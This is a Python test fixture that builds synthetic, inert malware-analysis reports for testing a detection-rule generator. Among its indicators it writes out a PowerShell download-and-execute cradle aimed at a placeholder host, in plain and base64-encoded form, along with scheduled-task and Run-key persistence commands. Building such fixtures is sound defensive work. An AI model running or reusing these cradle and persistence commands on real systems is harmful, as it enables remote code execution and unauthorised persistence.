"""Synthetic analysis reports for the rule generator tests (``tests/rules``).

Nothing in here is executed: the "samples" are small crafted files that only contain the
test indicators (``adapttest.invalid``, ``ADAPTTest-Agent/1.0``, ``ADAPTTest_rules_Mutex`` ...).
All temporary files live in ``%TEMP%\\adapt_rules_*`` folders created by :func:`make_tmp`.
"""

from __future__ import annotations

import base64
import hashlib
import logging
import shutil
import sys
import tempfile
import unittest
from pathlib import Path
from typing import Any, Optional

HERE = Path(__file__).resolve().parent
ROOT = HERE.parents[1]
for _p in (str(ROOT), str(HERE)):
    if _p not in sys.path:
        sys.path.insert(0, _p)

from adapt.core.config import Config  # noqa: E402
from adapt.core.context import AnalysisContext, AnalysisOptions  # noqa: E402
from adapt.core.environment import EnvironmentInfo  # noqa: E402
from adapt.core.models import (  # noqa: E402
    IOC, AnalysisReport, CommandEvent, Connection, DnsRecord, FileEvent, Finding, HttpRequest, ProcessInfo,
    RegistryEvent, Sample, TlsSession,
)
from adapt.core.tools import ToolLocator  # noqa: E402

logging.getLogger("adapt").setLevel(logging.CRITICAL)

# ----------------------------------------------------------------- indicators
DOMAIN = "adapttest.invalid"
WWW_DOMAIN = "www.adapttest.invalid"
URL = "http://adapttest.invalid/gate.php"
URI = "/gate.php"
WWW_URI = "/submit.php"
USER_AGENT = "ADAPTTest-Agent/1.0"
PUBLIC_IP = "93.184.216.34"
MUTEX = "ADAPTTest_rules_Mutex"
RUN_KEY = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
RUN_VALUE = "ADAPTTest_rules_Run"
CONFIG_KEY = r"HKCU\Software\ADAPTTest\Config"
PIPE = r"\\.\pipe\ADAPTTest_rules_pipe"
TASK = "ADAPTTest_rules_Task"
PDB = 'C:\\ADAPTTest\\say "hi"\\x.pdb'
CTRL_STRING = "ADAPTTest\x01ctl\x02marker!"
MARKER_ASCII = "ADAPTTest unique marker string one"
MARKER_WIDE = "ADAPTTest wide marker two"
ABSENT_STRING = "ADAPTTest string not in the sample at all"
ORIGINAL_NAME = "ADAPTTestOrig.exe"
JA3 = "e7d705a3286e19ea42f587b344ee6865"
BEACON = b"ADAPTTEST-BEACON v1 id=42\r\n"
BEACON_PORT = 8443
FAKE_IMPHASH = "0123456789abcdef0123456789abcdef"
CODE_BYTES = bytes.fromhex("558BEC83EC10535657 8B7D08 33F6 6A00 FF7508 E8".replace(" ", ""))
CODE_PATTERN = "55 8B EC 83 EC ?? 53 56 57 8B 7D 08 33 F6"
DROP_PATH = r"C:\Users\rulesuser\AppData\Roaming\ADAPTTest_rules_drop.exe"
CFG_PATH = r"C:\Users\rulesuser\AppData\Roaming\ADAPTTest\cfg.dat"
STAGED = r"C:\Users\rulesuser\AppData\Local\Temp\ADAPT_Staging\abc123\ADAPTTest_rules_sample.exe"
MEMORY_STRING = "ADAPTTest memory string alpha"
MEMORY_URL = "http://adapttest.invalid/mem.php"

# values that must never end up in a rule (noise, whitelisted, private)
USERNAME = "rulesuser"
HOSTNAME = "ADAPTTEST-HOST"
WHITELISTED_DOMAIN = "www.microsoft.com"
FLAGGED_WHITELISTED_DOMAIN = "adaptwhitelisted.invalid"
NOISE_DOMAIN = "adaptnoise.invalid"
NOISE_IP = "93.184.216.99"
NOISE_MARKERS = ("adaptnoise", "ADAPTNoise", "adaptwhitelisted", NOISE_IP, "UserAssist", "tmp1A2B", "conhost",
                 "0xffffffff", "whoami", "ADAPTNoiseScript")
PRIVATE_MARKERS = (USERNAME, HOSTNAME, "ADAPT_Staging", "abc123")

PS_SCRIPT = ("$wc = New-Object System.Net.WebClient; $wc.Headers.Add('User-Agent', 'ADAPTTest-Agent/1.0'); "
             "IEX $wc.DownloadString('http://adapttest.invalid/gate.php')")
PS_ENCODED = base64.b64encode(PS_SCRIPT.encode("utf-16-le")).decode("ascii")
PS_COMMAND = ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -ExecutionPolicy Bypass "
              "-EncodedCommand " + PS_ENCODED)

SCRIPT_DECODED = "IEX (New-Object Net.WebClient).DownloadString('http://adapttest.invalid/stage2.ps1')"
SCRIPT_MARKER = "ADAPTTest script marker value"


# ------------------------------------------------------------------- helpers
def make_tmp() -> Path:
    return Path(tempfile.mkdtemp(prefix="adapt_rules_"))


def remove_tmp(path: Optional[Path]) -> None:
    if path and Path(path).name.startswith("adapt_rules_"):
        shutil.rmtree(path, ignore_errors=True)


def make_config(tmp: Path, settings: Optional[dict[str, Any]] = None) -> Config:
    """Bundled defaults only (the user's configuration file is never read or written)."""
    cfg = Config(user_file=Path(tmp) / "adapt_rules_no_user_config.yaml")
    for key, value in (settings or {}).items():
        cfg.set(key, value)
    return cfg


def make_context(report: AnalysisReport, cfg: Config, tmp: Path) -> AnalysisContext:
    out = Path(tmp) / "out"
    out.mkdir(parents=True, exist_ok=True)
    return AnalysisContext(report=report, config=cfg, options=AnalysisOptions(), output_dir=out,
                           environment=EnvironmentInfo(username=USERNAME, hostname=HOSTNAME),
                           tools=ToolLocator(cfg))


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def sample_bytes() -> bytes:
    data = bytearray(b"MZ" + b"\x90\x00" * 30 + b"\x00" * 64)
    data += b"This program cannot be run in DOS mode.\r\r\n$\x00\x00"
    data += b"\x00" + URL.encode() + b"\x00"
    data += MUTEX.encode("utf-16-le") + b"\x00\x00"
    data += USER_AGENT.encode() + b"\x00GetProcAddress\x00"
    data += PDB.encode() + b"\x00"
    data += CTRL_STRING.encode("latin-1") + b"\x00"
    data += MARKER_ASCII.encode() + b"\x00"
    data += MARKER_WIDE.encode("utf-16-le") + b"\x00\x00"
    data += WHITELISTED_DOMAIN.encode() + b"\x00"
    data += CODE_BYTES
    data += b"\x00" * 256
    return bytes(data)


def dropped_bytes() -> bytes:
    return b"MZ" + b"\x00" * 30 + b"ADAPTTest dropped payload (inert test file)\x00"


def script_text() -> str:
    encoded = base64.b64encode(SCRIPT_DECODED.encode("utf-16-le")).decode("ascii")
    return ("# ADAPTTest inert test script - never executed\r\n"
            "$ErrorActionPreference = 'SilentlyContinue'\r\n"
            f"$marker = '{SCRIPT_MARKER}'\r\n"
            f"$enc = '{encoded}'\r\n"
            "Write-Output $marker\r\n")


# ------------------------------------------------------------------- reports
def build_pe_report(tmp: Path, name: str = "ADAPTTest_rules_sample.exe", variant: str = "") -> AnalysisReport:
    """Rich report of a (crafted, inert) PE sample with every data source the generators use.

    ``variant`` changes the sample bytes (and therefore the hash) for multi-sample tests.
    """
    tmp = Path(tmp)
    data = sample_bytes() + variant.encode()
    sample_path = tmp / name
    sample_path.write_bytes(data)
    sha = sha256_bytes(data)
    drop = dropped_bytes() + variant.encode()
    drop_copy = tmp / ("dropped_" + sha256_bytes(drop)[:12] + ".bin")
    drop_copy.write_bytes(drop)
    dsha = sha256_bytes(drop)

    rep = AnalysisReport(sample=Sample(
        path=str(sample_path), name=name, size=len(data), md5=hashlib.md5(data).hexdigest(),
        sha1=hashlib.sha1(data).hexdigest(), sha256=sha, file_type="PE32 executable (GUI) Intel 80386",
        category="pe_exe", extension=".exe", staged_path=STAGED))
    rep.verdict = "malicious"
    rep.score = 85
    rep.meta = {"host": {"hostname": HOSTNAME, "username": USERNAME}}

    # ---------------------------------------------------------------- static
    rep.static["fileinfo"] = {"magic_hex": data[:8].hex(), "size": len(data)}
    rep.static["strings"] = {"rule_candidates": [
        {"value": MARKER_ASCII, "encoding": "ascii", "offset": 300, "score": 9, "reason": "unique"},
        {"value": MARKER_WIDE, "encoding": "wide", "offset": 340, "score": 8, "reason": "unique"},
        {"value": CTRL_STRING, "encoding": "ascii", "offset": 280, "score": 7, "reason": "unique"},
        {"value": "GetProcAddress", "encoding": "ascii", "offset": 200, "score": 7, "reason": "api"},
        {"value": "This program cannot be run in DOS mode.", "encoding": "ascii", "offset": 64, "score": 6,
         "reason": "boilerplate"},
        {"value": WHITELISTED_DOMAIN, "encoding": "ascii", "offset": 400, "score": 6, "reason": "domain"},
        {"value": ABSENT_STRING, "encoding": "ascii", "offset": 500, "score": 6, "reason": "unique"},
    ]}
    rep.static["pe"] = {"imphash": FAKE_IMPHASH, "import_count": 40, "is_dotnet": False, "pdb_path": PDB,
                        "version_info": {"OriginalFilename": ORIGINAL_NAME, "CompanyName": "ADAPTTest"}}
    rep.static["ghidra"] = {"byte_patterns": [
        {"function": "FUN_00401000", "address": "0x401000", "pattern": CODE_PATTERN, "length": 14},
        {"function": "FUN_00402000", "address": "0x402000", "pattern": "(AA|BB) CC DD EE FF 00 11 22 33 44 55"},
        {"function": "FUN_00403000", "address": "0x403000", "pattern": "55 8B EC"},
    ]}

    # ------------------------------------------------------------------ IOCs
    rep.iocs += [
        IOC(type="url", value=URL, sources=["static:strings", "dynamic:http"], confidence="high"),
        IOC(type="domain", value=DOMAIN, sources=["static:strings", "dynamic:dns"], confidence="high"),
        IOC(type="domain", value=WWW_DOMAIN, sources=["dynamic:dns"], confidence="high"),
        IOC(type="ip", value=PUBLIC_IP, sources=["dynamic:network"], confidence="medium"),
        IOC(type="mutex", value=MUTEX, sources=["static:strings", "dynamic:handles"], confidence="high"),
        IOC(type="user_agent", value=USER_AGENT, sources=["static:strings", "dynamic:http"], confidence="high"),
        IOC(type="pdb_path", value=PDB, sources=["static:pe"], confidence="medium"),
        IOC(type="pipe", value=PIPE, sources=["dynamic:frida"], confidence="high"),
        IOC(type="domain", value=WHITELISTED_DOMAIN, sources=["static:strings"], confidence="low",
            whitelisted=True),
        IOC(type="domain", value=FLAGGED_WHITELISTED_DOMAIN, sources=["dynamic:dns"], confidence="high",
            whitelisted=True),
    ]
    rep.findings += [
        Finding(id="persistence_run_key", name="Run key persistence", severity=7, category="persistence",
                mitre=["T1547.001"], evidence=[RUN_VALUE]),
        Finding(id="c2_http", name="HTTP command and control", severity=6, category="c2",
                mitre=["T1071.001"], evidence=[URL]),
    ]

    # ------------------------------------------------------------- processes
    rep.processes += [
        ProcessInfo(pid=1000, ppid=900, name=name, image=STAGED, command_line=f'"{STAGED}"', is_root=True),
        ProcessInfo(pid=1001, ppid=1000, name="cmd.exe", image=r"C:\Windows\System32\cmd.exe",
                    command_line=r"C:\Windows\system32\cmd.exe /c whoami"),
        ProcessInfo(pid=1005, ppid=1001, name="whoami.exe", image=r"C:\Windows\System32\whoami.exe",
                    command_line="whoami"),
        ProcessInfo(pid=1006, ppid=1001, name="conhost.exe", image=r"C:\Windows\System32\conhost.exe",
                    command_line=r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1"),
        ProcessInfo(pid=1002, ppid=1000, name="powershell.exe",
                    image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", command_line=PS_COMMAND),
        ProcessInfo(pid=1003, ppid=1000, name="schtasks.exe", image=r"C:\Windows\System32\schtasks.exe",
                    command_line=f'schtasks.exe /create /tn {TASK} /tr "{DROP_PATH}" /sc onlogon /f'),
        ProcessInfo(pid=1004, ppid=1003, name="ADAPTTest_rules_drop.exe", image=DROP_PATH,
                    command_line=f'"{DROP_PATH}" --adapttest-flag', adopted=True),
        ProcessInfo(pid=2000, ppid=600, name="svchost.exe", image=r"C:\Windows\System32\svchost.exe",
                    command_line=r"C:\Windows\system32\svchost.exe -k netsvcs -p -s ADAPTNoiseSvc",
                    in_tree=False, noise=True),
    ]
    rep.commands += [
        CommandEvent(kind="process", command=PS_COMMAND, interpreter="powershell.exe", pid=1002, source="procmon"),
        CommandEvent(kind="powershell_decoded", command=PS_COMMAND, decoded=PS_SCRIPT, interpreter="powershell.exe",
                     pid=1002, source="decoder"),
        CommandEvent(kind="powershell_scriptblock", command=PS_SCRIPT, interpreter="powershell.exe", pid=1002,
                     source="etw"),
        CommandEvent(kind="powershell_scriptblock",
                     command="Write-Output 'ADAPTNoiseScript block from an unrelated process'",
                     interpreter="powershell.exe", pid=2000, source="etw"),
    ]

    # -------------------------------------------------------------- registry
    rep.registry += [
        RegistryEvent(action="value_set", key=RUN_KEY, value_name=RUN_VALUE, data=DROP_PATH, data_type="REG_SZ",
                      pid=1000, process=name, attributed=True),
        RegistryEvent(action="value_set", key=CONFIG_KEY, value_name="Enabled", data="1", data_type="REG_DWORD",
                      pid=1000, process=name, attributed=True),
        RegistryEvent(action="value_set",
                      key=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist"
                          r"\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\Count",
                      value_name="ADAPTUserAssistValue", data="x", data_type="REG_BINARY", pid=1000, attributed=True),
        RegistryEvent(action="value_set", key=r"HKLM\SOFTWARE\ADAPTNoise\Key", value_name="NoiseValue",
                      data="adaptnoise", data_type="REG_SZ", pid=2000, noise=True),
    ]

    # ----------------------------------------------------------------- files
    rep.files += [
        FileEvent(action="created", path=DROP_PATH, size=len(drop), sha256=dsha, is_executable=True, pid=1000,
                  process=name, attributed=True, dropped_copy=str(drop_copy)),
        FileEvent(action="created", path=CFG_PATH, size=12, pid=1004, attributed=True),
        FileEvent(action="created", path=r"C:\Users\rulesuser\AppData\Local\Temp\tmp1A2B.tmp", size=5, pid=1000,
                  attributed=True),
        FileEvent(action="created", path=r"C:\ProgramData\ADAPTNoise\noise.dat", size=5, pid=2000, noise=True),
    ]
    rep.dynamic["dropped_files"] = [{
        "path": DROP_PATH, "copy": str(drop_copy), "size": len(drop), "md5": hashlib.md5(drop).hexdigest(),
        "sha1": hashlib.sha1(drop).hexdigest(), "sha256": dsha, "file_type": "PE32 executable",
        "category": "pe_exe", "is_executable": True, "executed": True, "attributed": True,
    }]
    rep.dynamic["memory"] = {
        "interesting_strings": [MEMORY_STRING, MEMORY_URL, CFG_PATH, "adaptnoise.invalid/never"],
        "strings_iocs": {"url": [MEMORY_URL], "domain": [DOMAIN]},
    }
    # data contract of the handles monitor: [{pid, process, name}]
    rep.dynamic["handles"] = {"mutexes": [{"pid": 1000, "process": name, "name": MUTEX}]}

    # --------------------------------------------------------------- network
    net = rep.network
    net.dns += [
        DnsRecord(query=DOMAIN, answers=[PUBLIC_IP], pid=1002, process="powershell.exe", attributed=True),
        DnsRecord(query=WWW_DOMAIN, answers=[PUBLIC_IP], pid=1004, process="ADAPTTest_rules_drop.exe",
                  attributed=True),
        DnsRecord(query=WHITELISTED_DOMAIN, answers=["23.1.2.3"], whitelisted=True),
        DnsRecord(query=FLAGGED_WHITELISTED_DOMAIN, answers=[PUBLIC_IP], whitelisted=True),
        DnsRecord(query=NOISE_DOMAIN, answers=[NOISE_IP], noise=True),
    ]
    net.http += [
        HttpRequest(method="GET", host=DOMAIN, uri=URI, url=URL, user_agent=USER_AGENT, dst_ip=PUBLIC_IP,
                    dst_port=80, pid=1002, process="powershell.exe", attributed=True),
        HttpRequest(method="POST", host=WWW_DOMAIN, uri=WWW_URI, url=f"http://{WWW_DOMAIN}{WWW_URI}",
                    user_agent=USER_AGENT, dst_ip=PUBLIC_IP, dst_port=80, pid=1004, attributed=True),
        HttpRequest(method="GET", host=WHITELISTED_DOMAIN, uri="/pkiops/crl/x.crl",
                    url=f"http://{WHITELISTED_DOMAIN}/pkiops/crl/x.crl", user_agent="Microsoft-CryptoAPI/10.0",
                    dst_ip="23.1.2.3", whitelisted=True),
        HttpRequest(method="GET", host=NOISE_DOMAIN, uri="/adaptnoise.php", url=f"http://{NOISE_DOMAIN}/adaptnoise.php",
                    user_agent="ADAPTNoise-Agent/9.9", dst_ip=NOISE_IP, noise=True),
    ]
    net.tls += [
        TlsSession(sni=DOMAIN, dst_ip=PUBLIC_IP, dst_port=443, tls_version="TLS 1.2", ja3=JA3, pid=1004,
                   attributed=True),
        TlsSession(sni=NOISE_DOMAIN, dst_ip=NOISE_IP, dst_port=443, noise=True),
    ]
    net.connections += [
        Connection(protocol="tcp", dst_ip=PUBLIC_IP, dst_port=443, app_protocol="tls", domain=DOMAIN, pid=1004,
                   attributed=True),
        Connection(protocol="tcp", dst_ip=PUBLIC_IP, dst_port=BEACON_PORT, app_protocol="unknown",
                   payload_preview=BEACON.hex(), pid=1004, attributed=True),
        Connection(protocol="udp", dst_ip="192.168.1.1", dst_port=53, app_protocol="dns", attributed=True),
        Connection(protocol="tcp", dst_ip=NOISE_IP, dst_port=443, app_protocol="tls", domain=NOISE_DOMAIN,
                   payload_preview=b"ADAPTNOISE-PAYLOAD 1234567890".hex(), noise=True),
    ]
    return rep


def build_script_report(tmp: Path, name: str = "ADAPTTest_rules_script.ps1") -> AnalysisReport:
    """Static-only report of an inert PowerShell test script (base64 encoded command layer)."""
    tmp = Path(tmp)
    text = script_text()
    path = tmp / name
    path.write_bytes(text.encode("utf-8"))
    data = path.read_bytes()
    rep = AnalysisReport(sample=Sample(
        path=str(path), name=name, size=len(data), md5=hashlib.md5(data).hexdigest(),
        sha1=hashlib.sha1(data).hexdigest(), sha256=sha256_bytes(data), file_type="PowerShell script",
        category="script_powershell", extension=".ps1"))
    rep.verdict = "suspicious"
    rep.score = 55
    rep.static["strings"] = {"rule_candidates": [
        {"value": SCRIPT_MARKER, "encoding": "ascii", "offset": 70, "score": 9, "reason": "unique"},
    ]}
    rep.static["script"] = {
        "decoded_layers": [{"method": "base64 (UTF-16LE)", "content": SCRIPT_DECODED}],
        "suspicious_tokens": ["DownloadString", "Net.WebClient"],
    }
    rep.commands.append(CommandEvent(kind="script_static", command=SCRIPT_DECODED, interpreter="powershell.exe",
                                     source="static:script"))
    rep.iocs += [
        IOC(type="url", value="http://adapttest.invalid/stage2.ps1", sources=["static:script"], confidence="high"),
        IOC(type="domain", value=DOMAIN, sources=["static:script"], confidence="high"),
    ]
    rep.findings.append(Finding(id="script_download_cradle", name="Download cradle", severity=6,
                                category="execution", mitre=["T1059.001", "T1105"]))
    return rep


def build_empty_report(tmp: Path, name: str = "ADAPTTest_rules_empty.bin") -> AnalysisReport:
    """Report with nothing usable (only noise / whitelisted observations)."""
    tmp = Path(tmp)
    data = b"ADAPTTest empty sample\x00" * 4
    path = tmp / name
    path.write_bytes(data)
    rep = AnalysisReport(sample=Sample(path=str(path), name=name, size=len(data), sha256=sha256_bytes(data),
                                       category="unknown", extension=".bin"))
    rep.network.dns.append(DnsRecord(query=NOISE_DOMAIN, answers=[NOISE_IP], noise=True))
    rep.network.dns.append(DnsRecord(query=WHITELISTED_DOMAIN, answers=["23.1.2.3"], whitelisted=True))
    rep.network.http.append(HttpRequest(method="GET", host=WHITELISTED_DOMAIN, uri="/adaptnoise/x",
                                        user_agent="ADAPTNoise-Agent/9.9", dst_ip="23.1.2.3", whitelisted=True))
    rep.network.connections.append(Connection(protocol="tcp", dst_ip=NOISE_IP, dst_port=8080, noise=True,
                                              payload_preview=b"ADAPTNOISE-PAYLOAD 1234567890".hex()))
    rep.registry.append(RegistryEvent(action="value_set", key=r"HKLM\SOFTWARE\ADAPTNoise\Key", value_name="V",
                                      data="adaptnoise", noise=True))
    rep.files.append(FileEvent(action="created", path=r"C:\ProgramData\ADAPTNoise\noise.dat", noise=True))
    rep.iocs.append(IOC(type="domain", value=FLAGGED_WHITELISTED_DOMAIN, confidence="high", whitelisted=True))
    rep.processes.append(ProcessInfo(pid=2000, name="svchost.exe", image=r"C:\Windows\System32\svchost.exe",
                                     command_line="svchost.exe -k ADAPTNoiseSvc", in_tree=False, noise=True))
    return rep


def run_generator(cls, report: AnalysisReport, tmp: Path, settings: Optional[dict[str, Any]] = None,
                  options: Optional[dict[str, Any]] = None):
    """Instantiate ``cls`` with a fresh config and return ``(generator, ctx, rules)``."""
    cfg = make_config(tmp, settings)
    gen = cls(cfg)
    for key, value in (options or {}).items():
        cfg.set(f"plugins.{gen.name}.{key}", value)
    ctx = make_context(report, cfg, tmp)
    return gen, ctx, gen.generate(ctx)


# ------------------------------------------------------------------ test base
class RulesTestCase(unittest.TestCase):
    """Fresh ``%TEMP%\\adapt_rules_*`` folder per test plus shared assertions."""

    def setUp(self) -> None:
        self.tmp = make_tmp()
        self.addCleanup(remove_tmp, self.tmp)

    def run_gen(self, cls, report: AnalysisReport, settings: Optional[dict[str, Any]] = None,
                options: Optional[dict[str, Any]] = None):
        return run_generator(cls, report, self.tmp, settings, options)

    def assertNoMarkers(self, text: str, extra: tuple = ()) -> None:  # noqa: N802 - unittest style
        """Noise / whitelisted / private values must never end up in a rule."""
        low = str(text).lower()
        for marker in list(NOISE_MARKERS) + list(PRIVATE_MARKERS) + list(extra):
            self.assertNotIn(str(marker).lower(), low, f"unexpected value {marker!r} in generated rule text")
